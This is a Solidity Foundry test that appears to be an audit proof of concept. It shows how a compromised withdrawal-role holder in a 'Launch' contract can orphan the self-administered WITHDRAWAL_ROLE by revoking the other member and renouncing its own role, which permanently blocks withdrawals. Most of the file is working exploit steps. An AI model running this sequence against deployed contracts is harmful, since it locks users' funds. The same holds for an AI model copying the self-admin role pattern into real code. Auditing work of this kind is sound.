// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L10_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // Attacker is the (compromised) withdrawal address, the sole initial WITHDRAWAL_ROLE
        // holder granted by the protocol's own initialize(). No admin action needed.
        address attacker = testWithdrawalAddress;
        address member2 = address(0xCAFE);
        _attacker(attacker);
        _victim(member2);
        _protocol(address(launch));

        // Attacker (as withdrawal role admin) adds a second member, then attacks.
        vm.prank(attacker);
        launch.grantRole(WITHDRAWAL_ROLE, member2);

        // Probe 1: member2 grants WITHDRAWAL_ROLE to a new member (legitimate, succeeds)
        bytes memory data1 =
            abi.encodeWithSelector(launch.grantRole.selector, WITHDRAWAL_ROLE, address(0xBEEF));
        vm.prank(member2);
        bool okBefore = _probe("grant_role", address(launch), data1);
        assertTrue(okBefore, "probe1 failed");

        // Attack: compromised attacker revokes the other member and renounces its own role.
        // Because _setRoleAdmin(WITHDRAWAL_ROLE, WITHDRAWAL_ROLE), the role becomes permanently
        // orphaned: no one can grant it anymore, not even DEFAULT_ADMIN_ROLE.
        vm.startPrank(attacker);
        launch.revokeRole(WITHDRAWAL_ROLE, member2);
        launch.renounceRole(WITHDRAWAL_ROLE, attacker);
        vm.stopPrank();

        // Probe 2: member2 tries to grant the role to another new member (fresh, reverts)
        bytes memory data2 =
            abi.encodeWithSelector(launch.grantRole.selector, WITHDRAWAL_ROLE, address(0xF00D));
        vm.prank(member2);
        bool okAfter = _probe("grant_role", address(launch), data2);
        assertFalse(okAfter, "probe2 should revert");

        // Admin cannot recover the role: DEFAULT_ADMIN_ROLE is not the role admin for WITHDRAWAL_ROLE
        vm.prank(admin.addr);
        (bool adminOk,) = address(launch).call(
            abi.encodeWithSelector(launch.grantRole.selector, WITHDRAWAL_ROLE, address(0xBEEF))
        );
        assertFalse(adminOk, "admin should not be able to grant WITHDRAWAL_ROLE");

        // Consequence: withdrawals are permanently bricked (no WITHDRAWAL_ROLE holder exists)
        vm.prank(admin.addr);
        (bool wOk,) = address(launch).call(
            abi.encodeWithSelector(launch.withdraw.selector, address(currency), 0)
        );
        assertFalse(wOk, "withdraw should be inaccessible");
    }
}
